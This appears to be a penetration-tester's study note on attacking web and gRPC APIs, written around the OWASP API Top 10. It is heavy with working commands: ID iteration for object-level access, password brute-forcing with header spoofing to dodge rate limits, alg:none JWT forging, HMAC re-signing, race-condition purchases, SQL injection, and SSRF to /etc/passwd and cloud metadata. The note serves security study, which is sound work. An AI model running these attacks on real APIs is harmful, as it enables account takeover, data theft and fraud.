# API Attacks

#OWASP-API #BOLA #IDOR #Authentication #SSRF #SQLInjection #Authorization #RateLimiting #MassAssignment #WebAPI #gRPC #Protobuf #RequestSigning

## What is this?

Attacks on RESTful APIs targeting the OWASP API Security Top 10 — object-level and function-level auth bypass, data exposure, credential compromise, resource exhaustion, SSRF, injection, and poor inventory management. Unlike traditional web app attacks, API flaws are exploited through direct HTTP calls without a browser UI, often returning unfiltered JSON that exposes structure. Pairs with [[Server-Side Attacks]], [[SQL Injection]], [[Web Attacks]].

> [!note] A high-value concrete instance of every flaw here is a **SCIM** user-provisioning API (`/scim/v2/Users`) — bearer-token CRUD, BOLA on user IDs, mass-assignment ATO via `userName`/`active`: [[Standards & Protocols/SCIM|SCIM]].

> [!note] **Protocol reference** — for *why* these design properties are attackable (the concept side): [[Standards & Protocols/REST|REST]] (client-supplied IDs → BOLA, stateless tokens, verb tampering), [[Standards & Protocols/JSON|JSON]] (schemaless bodies → mass assignment / type confusion), [[Standards & Protocols/JWT|JWT]] (the stateless bearer/session token — `alg:none`, key confusion, cross-type reuse), and [[Standards & Protocols/SOAP|SOAP]] (the XML/WSDL/WS-Security API style — same authz bugs, plus XXE).

---

## Tools

| Tool | Use |
|---|---|
| `curl` / [[Tools/Web/Burpsuite\|Burp Suite]] | Manual API requests, JWT token inspection, response body analysis |
| [[Tools/Scanning/ffuf\|ffuf]] | Brute-force API parameters (user IDs, email+password pairs, file IDs, endpoint discovery) |
| [[Tools/Web/jwt_tool\|jwt_tool]] | Decode/tamper JWTs — `alg:none`, algorithm confusion, weak-secret cracking |
| [[Tools/Database/SQLMap\|sqlmap]] | Automate the SQL-injection-in-API-endpoints testing |
| `jq` | Parse and filter JSON responses, extract specific fields from API dumps |
| [CyberChef](https://gchq.github.io/CyberChef/) | Decode base64 payloads, encode/decode tokens, analyze obfuscated data |
| [Swagger UI](https://swagger.io/tools/swagger-ui/) | Explore API endpoints, test RBAC, inject payloads directly in the UI |
| [[Tools/Web/Burpsuite\|Burp Scanner]] | Automated API scanning, crawling, active checks |
| [OpenAPI generator tools](https://openapi-generator.tech/) | Convert OpenAPI/Swagger specs into client code for easier testing |
| [grpcurl](https://github.com/fullstorydev/grpcurl) | curl for gRPC — enumerate services via server reflection, call methods with JSON |
| [[Tools/Scanning/kiterunner\|kiterunner]] | API route discovery with Swagger-derived wordlists — finds `/api/v2/users/{id}`-shaped routes a flat wordlist misses |
| [[Tools/Web/Arjun\|Arjun]] | Hidden-parameter discovery (query + JSON body) — mass-assignment candidates (`apt install arjun`) |
| [[Tools/Web/git-dumper\|git-dumper]] | Rebuild an exposed `.git` directory when `git clone` can't |
| [[Tools/Recon/trufflehog\|trufflehog]] / [[Tools/Recon/gitleaks\|gitleaks]] | Scan dumped repos / JS bundles for live secrets |
| `protoc` | Protobuf compiler; `--decode_raw` reads an unknown protobuf blob with no `.proto` |

---

## Reconnaissance: API Enumeration & Fingerprinting

Before exploiting, map the entire API surface and identify the tech stack.

### Endpoint Discovery

```bash
# Extract endpoints from Swagger/OpenAPI spec
curl -s "http://<api>/swagger/v1.json" | jq '.paths | keys'
curl -s "http://<api>/openapi.json" | jq '.paths | keys'

# Common API path patterns — fuzz for hidden endpoints (Kali path; SecLists lives in /usr/share/seclists)
ffuf -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -u "http://<api>/api/FUZZ" -mc 200,401,403,405
# 405 counts too — the route exists, just not for GET (retry with -X POST)

# Quick check of common names — judge by status code, not body
for endpoint in users admin products orders settings config debug test export; do
  printf '%-10s %s\n' "$endpoint" "$(curl -s -o /dev/null -w '%{http_code}' "http://<api>/api/v1/$endpoint")"
done

# Extract endpoints from a source map — the code is in .sourcesContent (.sources is only file paths)
curl -s "http://<api>/assets/app.js.map" | jq -r '.sourcesContent[]?' \
  | grep -oE '/api/[A-Za-z0-9_./${}-]+' | sort -u
# lab-checked: .sources gave "/api/client.ts" (a filename); .sourcesContent gave the three real routes

# Route-shaped brute force (kiterunner ships Swagger-derived route lists)
kr scan http://<api> -w routes-large.kite
```

### Tech Stack Fingerprinting

```bash
# Check response headers for framework signatures
curl -i "http://<api>/api/v1/health" | grep -iE "Server|X-Powered-By|X-AspNet-Version"
# Output: X-AspNet-Version: 4.0.30319 → .NET
#         Server: nginx → nginx (often used with Node/Python)

# Error messages reveal the framework
curl "http://<api>/api/v1/users/nonexistent'" 2>&1 | head -20
# Look for: "ASP.NET", "Django", "Flask", "Express", "Spring", etc.

# Behavioral fingerprinting
# Test response to invalid JSON
curl -X POST "http://<api>/api/v1/test" \
  -H "Content-Type: application/json" \
  -d '{invalid json}'
# Different frameworks parse/reject differently

# Check if API version is in response headers or body
curl -s "http://<api>/api/v1/health" | jq '.version'
curl -i "http://<api>/api/v1/health" | grep -i version
```

---

## gRPC & Protobuf APIs

Everything above assumes JSON over HTTP/1.1. Internal and mobile-backend services increasingly speak **gRPC** — protobuf over HTTP/2 — where the request body is binary, there are no URL parameters to tamper, and Burp shows you nothing useful until it is decoded. The vulnerability classes are unchanged (BOLA, BFLA, mass assignment all apply); only the transport and tooling differ.

**Recognising it:**

| Tell | Meaning |
|---|---|
| `content-type: application/grpc` | Native gRPC over HTTP/2 |
| `content-type: application/grpc-web` / `-web-text` | **grpc-web** — browser-compatible, runs over HTTP/1.1, so it proxies through Burp normally (`-text` is base64) |
| Path shaped `/package.Service/Method` | gRPC routing — the "endpoint" is a service+method, not a REST path |
| `grpc-status` / `grpc-message` response headers | Errors ride headers, not the body — a `200` can still be a failure |
| Binary body, no JSON | Protobuf wire format |

### Enumerate via Server Reflection

If reflection is enabled (common on internal services), the API documents itself — no spec hunting required:

```bash
# Release binary (not in Kali apt). Prefer it over `go install`: built with Kali's Go 1.27,
# grpcurl 1.9.4 panics on -msg-template; the release build works (both tested).
curl -s https://api.github.com/repos/fullstorydev/grpcurl/releases/latest \
  | grep -o 'https://[^"]*linux_x86_64\.tar\.gz' | head -1 | xargs curl -sL | tar xz grpcurl

# List services, then methods on one, then a method's full signature
grpcurl -plaintext <TARGET_IP>:<PORT> list
grpcurl -plaintext <TARGET_IP>:<PORT> list my.package.AccountService
grpcurl -plaintext <TARGET_IP>:<PORT> describe my.package.AccountService.GetAccount

# Dump the .proto definitions straight out of reflection — your offline map of the API
grpcurl -plaintext -proto-out-dir ./protos <TARGET_IP>:<PORT> describe my.package.AccountService

# Call a method (JSON in, JSON out — grpcurl handles the protobuf encoding)
grpcurl -plaintext -d '{"id": 1234}' <TARGET_IP>:<PORT> my.package.AccountService/GetAccount

# Authenticated call; -H repeats for multiple headers
grpcurl -plaintext -H 'authorization: Bearer <token>' -d '{"id": 1234}' <TARGET_IP>:<PORT> my.package.AccountService/GetAccount

# TLS variants: drop -plaintext for TLS; -insecure skips cert validation; -cert/-key for mTLS
grpcurl -insecure -d '{"id":1234}' <TARGET_IP>:443 my.package.AccountService/GetAccount
grpcurl -cert client.pem -key client.key <TARGET_IP>:443 list
```

> [!tip] `-msg-template` prints a JSON skeleton for a **message type**, which beats guessing field names. Describing the *method* only shows its signature (`rpc GetAccount ( .my.package.GetAccountRequest ) returns …`) — describe the request type it names:
> ```bash
> grpcurl -plaintext -msg-template <TARGET_IP>:<PORT> describe my.package.GetAccountRequest
> ```
> Lab-verified against grpcurl's reflection test server: `list` → `describe` → `-proto-out-dir` (wrote `test.proto`) → `-msg-template` on the request type printed the full template.

### When Reflection Is Disabled

```bash
# 1. Find the .proto or descriptor set in the client — mobile APKs and JS bundles ship them
unzip -o app.apk -d apk/ && find apk/ -name '*.proto' -o -name '*.pb' -o -name '*.protoset'

# 2. Drive grpcurl from those files instead of reflection
grpcurl -import-path ./protos -proto account.proto -plaintext <TARGET_IP>:<PORT> list
grpcurl -protoset ./api.protoset -plaintext <TARGET_IP>:<PORT> list

# 3. No schema at all? Decode a captured body structurally — field numbers + wire types,
#    enough to spot an id/role field worth tampering.
protoc --decode_raw < captured_body.bin
```

> [!note] **BOLA is the same bug here, just harder to see.** `GetAccount{id: 1234}` is exactly `GET /accounts/1234` — increment the id and check whether another tenant's object comes back. Because the field names come from the `.proto`, reflection also hands you the **mass-assignment** candidates for free: any field in the request message that the UI never sets (`role`, `is_admin`, `account_type`) is worth submitting.

> [!warning] Reflection being enabled in production is itself a finding (**API9 / API8** — it exposes the full internal service surface), but it is an *information disclosure*, not authorization. Don't report it as a critical on its own; report what it let you reach.

### Non-REST Surfaces — Where to Go Next

| Surface | Note |
|---|---|
| GraphQL endpoint (`/graphql`) | [[Intro to GraphQL]] for the model, [[GraphQL Attacks]] for the offensive toolkit |
| WebSocket / subscription channels | [[Techniques/WebSockets\|WebSockets]] |
| SOAP / XML endpoints | [[Standards & Protocols/SOAP\|SOAP]] |

---

## Testing Methodology: Structured API Audit Workflow

A repeatable workflow to systematically test an API:

1. **Reconnaissance** — Enumerate endpoints, fingerprint tech stack, identify auth method
2. **Authentication** — Test weak credentials, bypass attempts, token manipulation
3. **Authorization** — BOLA/IDOR, BFLA, role-based access control
4. **Data Exposure** — Excessive data, sensitive fields in responses
5. **Data Manipulation** — Mass assignment, race conditions, state modification
6. **Resource Limits** — Unrestricted uploads, rate-limiting, DOS
7. **Injection** — SQL, command, template, SSRF, path traversal
8. **Logic Flaws** — Business logic bypass, pricing manipulation, discount abuse
9. **Caching** — Poisoning, header manipulation, stale data
10. **Chaining** — Combine findings for greater impact

```bash
# Phase 1: Auth & Roles
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/roles/current-user" | jq '.roles'

# Phase 2: Enumerate all endpoints and test each with current JWT
curl -s "http://<api>/swagger.json" | jq -r '.paths | keys[]' | while read endpoint; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $JWT" "http://<api>$endpoint")
  echo "$endpoint: $status"
done

# Phase 3: Test each endpoint for BOLA (swap IDs)
# Phase 4: Check data exposure (are sensitive fields returned?)
# Phase 5: Test data modification (PATCH/POST with extra fields)
# Phase 6: Fuzz for injection in every string parameter
```

---

## BOLA / IDOR (Broken Object Level Authorization)

An authenticated user can access another user's data by guessing or iterating object IDs (UUIDs, integers) — the API checks you're *authenticated* but not that you *own* the resource.

### Identify

Parameters that reference object IDs: URL paths (`/suppliers/{ID}`, `/reports/{ID}`), query strings (`?userID=`, `?companyID=`). Test whether you can swap someone else's ID and still retrieve their data.

```bash
# Get your own data first
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/suppliers/current-user"
# Response contains your companyID: abc-123-def

# Try accessing another company's report by ID
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/supplier-companies/yearly-reports/1"
# If you get back a report for a *different* companyID, BOLA confirmed

# Mass exploit — iterate all IDs
for ((i=1; i<=20; i++)); do
  curl -s -H "Authorization: Bearer $JWT" \
    "http://<api>/api/v1/supplier-companies/yearly-reports/$i" | jq
done
```

> [!tip]
> Integer IDs are easier to brute-force than UUIDs. Start with small integers (1-100); if nothing works, check Burp history to see what IDs the app actually uses.

---

## Broken Authentication

The API fails to enforce rate-limiting on login/password-reset endpoints, or uses weak password policies, making credential brute-force feasible.

> [!note] The web-login view of these same flaws — user enumeration, credential stuffing, MFA/reset abuse — is in [[Class notes/HTB Academy/CWES Claude/Broken Auth|Broken Auth]]; brute-force tradecraft in [[Class notes/HTB Academy/CPTS v2 (claude)/Login Brute Forcing|Login Brute Forcing]] and [[Class notes/HTB Academy/CPTS v2 (claude)/Password Attacks|Password Attacks]].

### Weak Password Policy

```bash
# Test password requirements
curl -X PATCH "http://<api>/api/v1/customers/current-user" \
  -H "Authorization: Bearer $JWT" \
  -H "Content-Type: application/json" \
  -d '{"password":"pass"}'
# Response: "Password must be at least 6 characters"

# If accepted passwords are only 6+ chars, brute-force is realistic
curl -X PATCH "http://<api>/api/v1/customers/current-user" \
  -H "Authorization: Bearer $JWT" \
  -H "Content-Type: application/json" \
  -d '{"password":"123456"}'
# If accepted → password policy is weak
```

### Brute-Force Login (No Rate-Limiting)

Identify the failure message from a failed login first:

```bash
curl -X POST "http://<api>/api/v1/authentication/customers/sign-in" \
  -H "Content-Type: application/json" \
  -d '{"Email":"victim@example.com","Password":"wrong"}'
# Response: {"error":"Invalid Credentials"}
```

Fuzz email + password pairs:

```bash
# Save target emails to a file
cat > emails.txt << EOF
victim1@example.com
victim2@example.com
EOF

# Fuzz passwords against those emails
ffuf -w /usr/share/seclists/Passwords/Common-Credentials/xato-net-10-million-passwords-10000.txt:PASS \
  -w emails.txt:EMAIL \
  -u "http://<api>/api/v1/authentication/customers/sign-in" \
  -X POST \
  -H "Content-Type: application/json" \
  -d '{"Email":"EMAIL","Password":"PASS"}' \
  -fr "Invalid Credentials" \
  -t 100
```

> [!tip]
> The `-fr` filter removes responses that match the *failure* message, leaving only successful logins visible.

### Rate-Limiting Bypass

If the login endpoint is rate-limited, try rotation techniques:

First work out **what the limiter keys on** — send requests until you're blocked, then change one thing at a time and see which change resets the counter:

```bash
# Client-IP headers the app may trust for keying (send one per test)
#   X-Forwarded-For  X-Real-IP  X-Client-IP  X-Originating-IP  True-Client-IP  CF-Connecting-IP  Forwarded: for=
for pass in password1 password2 password3; do
  curl -s -X POST "http://<api>/api/v1/authentication/customers/sign-in" \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 10.$((RANDOM % 256)).$((RANDOM % 256)).$((RANDOM % 256))" \
    -d "{\"Email\":\"victim@example.com\",\"Password\":\"$pass\"}"
done

# Keyed on the username string? Variants that the login still normalises to the same account:
#   Victim@example.com   victim@example.com%20   " victim@example.com"   victim+1@example.com (if the IdP strips +tags)

# Keyed per request, not per attempt? One request, many guesses:
#   JSON array body       [{"Email":"v@x","Password":"a"},{"Email":"v@x","Password":"b"}]
#   GraphQL aliases       see [[GraphQL Attacks]] — batching
```
ffuf equivalent of the header trick: add `-H "X-Forwarded-For: FUZZIP"` with a second wordlist of IPs (`-w ips.txt:FUZZIP`, mode `pitchfork`).

> [!warning]
> Brute-forcing real accounts can lock them out — confirm the lockout policy and agree on test accounts in the rules of engagement first.

### JWT / Token Attacks

Inspect and manipulate JWT tokens to escalate privileges or reuse tokens across services.

> [!note] Full JWT attack methodology (algorithm confusion, `kid`/`jwks` injection, key cracking) in [[Techniques/JWT Attacks|JWT Attacks]] with [[Tools/Web/jwt_tool|jwt_tool]]; the token model behind it in [[Techniques/OAuth-OIDC-SAML|OAuth-OIDC-SAML]].

```bash
# Decode a JWT — it's base64URL (uses -_ instead of +/, no = padding),
# so plain `base64 -d` often errors "invalid input" on real tokens.
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
# Robust decode — translate to std base64 and let jq handle padding:
echo $TOKEN | cut -d. -f1 | jq -R 'gsub("-";"+")|gsub("_";"/")|@base64d|fromjson'  # header
echo $TOKEN | cut -d. -f2 | jq -R 'gsub("-";"+")|gsub("_";"/")|@base64d|fromjson'  # payload (claims)

# Look for role claims, user IDs, expiry
# Example claims: {"sub":"user123","role":"admin","exp":1720000000}

# Unsigned token (alg=none) — NOT the same as algorithm confusion (RS256→HS256, see JWT Attacks)
# Build it: base64url each part, empty signature, keep the trailing dot
b64u(){ printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
echo "$(b64u '{"alg":"none","typ":"JWT"}').$(b64u '{"sub":"attacker","role":"admin"}')."
# → eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdHRhY2tlciIsInJvbGUiOiJhZG1pbiJ9.
# Also try "None", "NONE", "nOnE" — some libraries' blocklists are case-sensitive

# Test if API accepts it
curl -H "Authorization: Bearer <crafted-token>" \
  "http://<api>/api/v1/admin/endpoint"

# Token reuse — same JWT across multiple services
# If your API and a partner API share the same secret key
STOLEN_TOKEN="eyJhb..."
curl -H "Authorization: Bearer $STOLEN_TOKEN" \
  "http://partner-api.example.com/api/v1/profile"
```

> [!tip]
> Decode locally (the `jq` lines above, or `jwt_tool <token>`) rather than pasting client tokens into a website. Check the `exp` claim to see if it's expired, and the `iat`/`nbf` claims for timing attacks.

---

### Signed Requests (HMAC) — When Tampering Breaks Everything

Some APIs sign each request, so the moment you change *any* parameter the server answers `401 invalid signature`. This is the most common reason a tester wrongly concludes an API is not vulnerable to BOLA or mass assignment: **the authorization bug is still there, you just can't reach it until you can re-sign.**

**Tells:** an `X-Signature` / `X-Hmac` / `sign` / `hash` header or query param, usually alongside a `timestamp` and sometimes a `nonce`.

```http
POST /api/v2/transfer HTTP/1.1
X-Timestamp: 1758499200
X-Nonce: 8f14e45f
X-Signature: 6b3a55e0261b0304143f805a24924d0c1c44524821305f31d9277843b8a10f4e
```

**Work it in this order:**

1. **Find the key.** Client-side signing means the key ships with the client — decompile the mobile app (`apktool d app.apk`, then grep for the header name) or search the JS bundle. A signing key recoverable from the client is *itself* the finding; see [[#API Key & Credential Leakage]].
2. **Work out the canonical string.** Usually some concatenation of method, path, sorted query, body, and timestamp. The client code tells you the exact order and separators.
3. **Re-sign automatically** so normal testing resumes — wrap it rather than computing hashes by hand:

```python
# Minimal re-signer — adapt the canonical string to what the client actually does
import hashlib, hmac, time, requests

KEY = b"<key recovered from the client>"

def signed(method, path, body=""):
    ts  = str(int(time.time()))
    msg = f"{method}\n{path}\n{body}\n{ts}".encode()      # ← match the client's format exactly
    sig = hmac.new(KEY, msg, hashlib.sha256).hexdigest()
    return {"X-Timestamp": ts, "X-Signature": sig}

body = '{"account_id": 1234, "role": "admin"}'               # now tamper freely
print(requests.post("https://<api>/api/v2/transfer", data=body,
                    headers=signed("POST", "/api/v2/transfer", body)).text)
```

**Then test the signing scheme itself** — it fails more often than the crypto suggests:

| Weakness | Test |
|---|---|
| Signature doesn't cover everything | Sign a valid request, then change a field that *isn't* in the canonical string (often the body, or a header) — if it's accepted, tamper that field freely with the original signature |
| No replay protection | Resend a captured signed request verbatim. Still works an hour later? No timestamp window. Works twice? No nonce tracking |
| Signature not actually verified | Send a syntactically valid but wrong signature, an **empty** one, and the header **removed entirely** — all three get skipped surprisingly often |
| Truncated / non-constant-time compare | A server comparing only the first N chars accepts many forgeries |
| Delimiter-free concatenation | If the canonical string is `a+b` with no separator, `("12","34")` and `("1","234")` sign identically — move a character across a field boundary to forge |

> [!tip] Test "is it verified at all" **first** — it is the cheapest check and it short-circuits the whole key-recovery effort when the answer is no.

---

## Excessive Data Exposure (Broken Object Property Level Authorization)

The API returns sensitive fields to users who shouldn't see them — PII, internal IDs, email addresses, phone numbers in responses meant for public consumption.

### Identify

```bash
# Check what fields are in a supposedly "public" API response
curl -s "http://<api>/api/v1/suppliers" | jq '.[] | keys'
# If output includes: ["id", "companyID", "name", "email", "phoneNumber"]
# BUT should only be: ["id", "name"]
# → Excessive Data Exposure

# Compare with what the UI shows (often fewer fields)
# Proof: customers can now directly contact suppliers, bypassing marketplace fees
```

---

## Race Conditions

Two concurrent requests reach the API simultaneously, bypassing checks that assume sequential execution (e.g., balance checks, duplicate prevention, stock limits).

### Identify

```bash
# Scenarios vulnerable to race conditions:
# - Purchase with balance check
# - Duplicate order prevention
# - Stock deduction
# - Coupon reuse limits

# Send requests in parallel (not sequentially). GNU parallel is NOT installed on Kali by default —
# xargs -P and curl's own -Z/--parallel are always there:
export JWT
seq 1 2 | xargs -P 2 -I{} curl -s -X POST "http://<api>/api/v1/purchase" \
  -H "Authorization: Bearer $JWT" -H "Content-Type: application/json" \
  -d '{"item_id":"abc","quantity":1}'

# If both succeed when they shouldn't (e.g., both deduct from same balance)
# or if a unique constraint is bypassed → race condition

# Exploit: drain balance, claim coupon twice, buy unlimited stock
```

### Exploitation Example

```bash
# Attacker account has $10 balance
# Attacker sends 11 parallel purchase requests for $1 each
# Race condition: all 11 requests pass balance check before any deduction
# Result: $10 balance → $0, but 11 items purchased

# One curl process, 11 transfers started at once
curl -s -Z --parallel-immediate --parallel-max 50 -X POST \
  -H "Authorization: Bearer $JWT" -H "Content-Type: application/json" \
  -d '{"product_id":"xyz","price":1}' \
  $(for i in $(seq 1 11); do printf 'http://<api>/api/v1/purchase -o /dev/null '; done)
```

Lab-verified against a local check-then-use endpoint (balance 10, 200 ms gap between check and debit): 15 sequential purchases → 10 items, balance 0; 15 via `xargs -P 15` **or** `curl -Z` → **15 items, balance −5**.

> [!tip] **Narrow windows need the single-packet attack.** Separate curl processes land milliseconds apart — enough for a 200 ms window, not for a 1 ms one. Burp Repeater → group the tabs → **Send group in parallel** (over HTTP/2 it holds back the last byte of every request and releases them in one TCP packet), or Turbo Intruder's `race-single-packet-attack.py`. Full method in [[Sr Tester Role/Topics/Race Condition Attacks|Race Condition Attacks]].

> [!warning]
> Race condition exploits can cause financial loss or inventory desync. Only test on authorized, non-production systems.

---

## Mass Assignment (Broken Object Property Level Authorization)

The API accepts fields in PATCH/PUT requests that the user shouldn't be able to modify (roles, pricing, discount flags, exemption status, admin flags).

### Identify

```bash
# Check the GET response to see what fields exist
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/supplier-companies/current-user" | jq
# Response includes: {"isExemptedFromMarketplaceFee": false, ...}

# Try to modify it in a PATCH request
curl -X PATCH "http://<api>/api/v1/supplier-companies" \
  -H "Authorization: Bearer $JWT" \
  -H "Content-Type: application/json" \
  -d '{"SupplierCompanyID":"abc-123","isExemptedFromMarketplaceFee":1}'
# If the API accepts it and updates the field → Mass Assignment

# Verify the change took effect
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/supplier-companies/current-user" | jq '.isExemptedFromMarketplaceFee'
# Output: 1 (now exempt from fees)
```

> [!tip]
> Enumerate all fields from GET responses, then try submitting them in PATCH/PUT bodies. The API might accept fields it shouldn't. Fields the GET *doesn't* return can still be writable — guess them (`role`, `isAdmin`, `is_admin`, `verified`, `balance`, `tenantId`) or discover them: `arjun -u "http://<api>/api/v1/users/me" -m JSON --headers "Authorization: Bearer $JWT"`. Try the casing the framework uses (`IsAdmin` for .NET, `is_admin` for Django/Rails) and nested forms (`{"user":{"role":"admin"}}`).

---

## Unrestricted Resource Consumption

File upload/download endpoints don't validate size or file type, allowing disk exhaustion or malware distribution.

### Large File Upload

```bash
# Create a large junk file with .pdf extension
dd if=/dev/urandom of=huge.pdf bs=1M count=100

# Upload it
curl -X POST "http://<api>/api/v1/supplier-companies/certificates-of-incorporation" \
  -H "Authorization: Bearer $JWT" \
  -F "file=@huge.pdf" \
  -F "CompanyID=abc-123"
# If accepted without size validation → repeat 10+ times to fill disk
```

### Malicious File Type

```bash
# Create a fake .exe
dd if=/dev/urandom of=shell.exe bs=1M count=10

# Upload it masquerading as a PDF
curl -X POST "http://<api>/api/v1/supplier-companies/certificates-of-incorporation" \
  -H "Authorization: Bearer $JWT" \
  -F "file=@shell.exe" \
  -F "CompanyID=abc-123"
# If accepted → file may be executable or accessible to admins

# Check if it's publicly accessible
curl -s "http://<api>/SupplierCompaniesCertificatesOfIncorporations/shell.exe" \
  -o shell.exe
```

> [!warning]
> Only do this on authorized targets. Filling disk or uploading actual malware is destructive and illegal without explicit consent.

---

## Broken Function Level Authorization (BFLA)

An endpoint requires a role (e.g. `ProductDiscounts_GetAll`), but the API doesn't actually check it — anyone can call the endpoint.

### Identify

```bash
# Check your roles
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/roles/current-user"
# Response: [] (no roles, or roles don't include ProductDiscounts_GetAll)

# Try calling the protected endpoint anyway
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/products/discounts"
# If it returns data despite you not having the role → BFLA
```

---

## Unrestricted Access to Sensitive Business Flows (API6:2023)

The endpoint is technically authorized, but the *business flow* behind it can be automated at a scale the business never intended — bulk-buying limited stock for resale, mass-creating accounts, spamming invites, scraping the full catalog. Each individual request is legitimate; the abuse is volume + automation, so there's no broken authz check to point at.

### Identify

```bash
# Flows worth automating (real-world value when scripted):
#  - purchase/checkout  → scalping limited stock
#  - account/invite create → spam, referral/discount abuse
#  - comment/review    → reputation manipulation
#  - search/pagination → full catalogue scrape

# Test: can the flow be scripted with no CAPTCHA / device check / velocity limit?
for i in $(seq 1 100); do
  curl -s -H "Authorization: Bearer $JWT" -X POST "http://<api>/api/v1/checkout" \
    -d '{"item_id":"limited-drop","qty":1}'
done
# All 100 succeed with no throttling/CAPTCHA → API6
```

> [!note]
> API6 is about the *rate of legitimate use*, not a broken auth check — mitigations are business-flow controls (CAPTCHA, device fingerprinting, velocity limits), not just authorization.

---

## HTTP Method Override

The API filters certain HTTP methods (DELETE blocked, but POST allowed). Bypass by telling the server to treat POST as DELETE via a header or parameter.

```bash
# X-HTTP-Method-Override header
curl -X POST "http://<api>/api/v1/products/123" \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "Authorization: Bearer $JWT"
# Server interprets as DELETE instead of POST

# _method parameter in POST body
curl -X POST "http://<api>/api/v1/products/123" \
  -d "_method=DELETE&id=123" \
  -H "Authorization: Bearer $JWT"

# Custom header variations (try if above don't work)
# X-Method-Override, X-Real-Method, HTTP-Method-Override
```

> [!tip]
> Useful when DELETE/PATCH are blocked at the WAF/load-balancer level but POST passes through. Often works on APIs that were retrofitted with method restrictions.

---

## SSRF via Controlled File Paths

The API accepts a file path or URL parameter and serves it back. Abuse it to read local files (`/etc/passwd`) or access internal services.

### File Scheme SSRF

```bash
# The API has a field like certificateURI that you can modify via PATCH
curl -X PATCH "http://<api>/api/v1/supplier-companies" \
  -H "Authorization: Bearer $JWT" \
  -H "Content-Type: application/json" \
  -d '{"SupplierCompanyID":"abc-123","CertificateOfIncorporationPDFFileURI":"file:///etc/passwd"}'

# Now fetch the certificate (which points to /etc/passwd)
curl -H "Authorization: Bearer $JWT" \
  "http://<api>/api/v1/supplier-companies/abc-123/certificates-of-incorporation" | jq '.base64Data'
# Decode the base64 to read /etc/passwd
echo "<base64-string>" | base64 -d
```

### Webhook / Callback SSRF

The API accepts a webhook URL that it will POST to later (for notifications, payment confirmations, etc.). Abuse it to make the server SSRF to internal resources.

```bash
# Register a webhook pointing at internal service
curl -X POST "http://<api>/api/v1/webhooks" \
  -H "Authorization: Bearer $JWT" \
  -H "Content-Type: application/json" \
  -d '{"EventType":"order.paid","CallbackURL":"http://127.0.0.1:8080/admin"}'

# Trigger the event (place an order, complete a payment, etc.)
# The API will POST to your CallbackURL
# If it's internal, you'll receive the response or can exfil data

# Attacker-controlled URL to receive the callback
# Listen on your server
nc -lnvp 8001
# Or use Burp Collaborator, interactsh to capture the request

# Internal resource access via webhook
# Point webhook at cloud metadata
curl -X POST "http://<api>/api/v1/webhooks" \
  -H "Authorization: Bearer $JWT" -H "Content-Type: application/json" \
  -d '{"CallbackURL":"http://169.254.169.254/latest/meta-data/"}'
# The API server will fetch this and may log/return the response
```

> [!note] **Which metadata endpoints a plain SSRF can actually read.** AWS **IMDSv1** answers a bare GET; **IMDSv2** needs a `PUT /latest/api/token` first and then an `X-aws-ec2-metadata-token` header — a webhook that only sends GET/POST with fixed headers can't do that, so an empty result on AWS often means "v2 enforced", not "not vulnerable". Azure requires `Metadata: true`, GCP requires `Metadata-Flavor: Google`. If the SSRF lets you set headers, include them; if not, pivot to internal HTTP services instead. Detail: [[Server-Side Attacks]].

> [!tip]
> Webhooks are often logged or their responses are stored/displayed to admins. Even if you don't see the response immediately, check logs/admin panels later.

---

## SQL Injection in API Endpoints

User-controlled parameters (especially substring searches) land directly in SQL queries without parameterization.

### Identify

```bash
# Normal request
curl "http://<api>/api/v1/products/laptop/count"
# Response: {"productsCount": 18}

# Inject a quote to break syntax
curl "http://<api>/api/v1/products/laptop%27/count"
# Response: {"errorMessage": "An error has occurred!"}
# If error changes → potential SQL injection

# Exploit — OR 1=1 to return all records
curl "http://<api>/api/v1/products/laptop%27%20OR%201%3D1%20--%20/count"
# Response: {"productsCount": 720} (all products in table, not just laptops)
```

> [!tip]
> URL-encode single quotes (`%27`), spaces (`%20`) and `#` (`%23` — otherwise it's treated as the URL fragment and never sent). Hyphens don't need encoding.

**sqlmap on a path segment** — mark the injection point with `*`, and pass the token:

```bash
sqlmap -u "http://<api>/api/v1/products/laptop*/count" -H "Authorization: Bearer $JWT" --batch --level 3
# JSON body: save the Burp request to req.txt and mark the value: {"name":"laptop*"} → sqlmap -r req.txt
```
See [[SQL Injection]] for the manual technique.

---

## CORS Misconfiguration

The API trusts attacker-controlled origins **and** allows credentials, so a page on another origin can read authenticated responses in the victim's browser. Full technique: [[Techniques/CORS Misconfiguration|CORS Misconfiguration]].

```bash
# Check CORS headers in API response
curl -i "http://<api>/api/v1/data" \
  -H "Origin: https://attacker.com"
# Look for: Access-Control-Allow-Origin: https://attacker.com (or *)
#           Access-Control-Allow-Credentials: true

# If both are set to allow attacker origin + credentials, exploit it:
# 1. Attacker hosts malicious JS on attacker.com
# 2. Victim visits attacker.com
# 3. JS makes authenticated request to API using victim's browser credentials
# 4. API allows it because CORS allows attacker.com
# 5. Attacker can read/modify victim's data

# Origin-validation tricks (swap target.com for the real domain) — look for a reflection + ACAC: true
for o in https://attacker.com null https://target.com.attacker.com https://attackertarget.com http://target.com; do
  printf '%-36s ' "$o"; curl -s -o /dev/null -D - "http://<api>/api/v1/data" -H "Origin: $o" \
    | grep -iE '^access-control-allow-(origin|credentials)' | tr -d '\r' | tr '\n' ' '; echo
done
```

> [!warning] **`*` is not the bug people think.** Browsers refuse to send credentials when the response says `Access-Control-Allow-Origin: *`, even if `Allow-Credentials: true` is also present — so `*` only exposes data that's readable *without* the victim's cookies (fine to report for internal APIs reachable from the victim's network, otherwise usually low). The exploitable case is a **reflected or `null` origin plus `Access-Control-Allow-Credentials: true`**. Bearer-token APIs that never use cookies are not CORS-exploitable this way — the attacker's page has no token to send.

**PoC page** (host on the reflected origin; victim opens it while logged in):

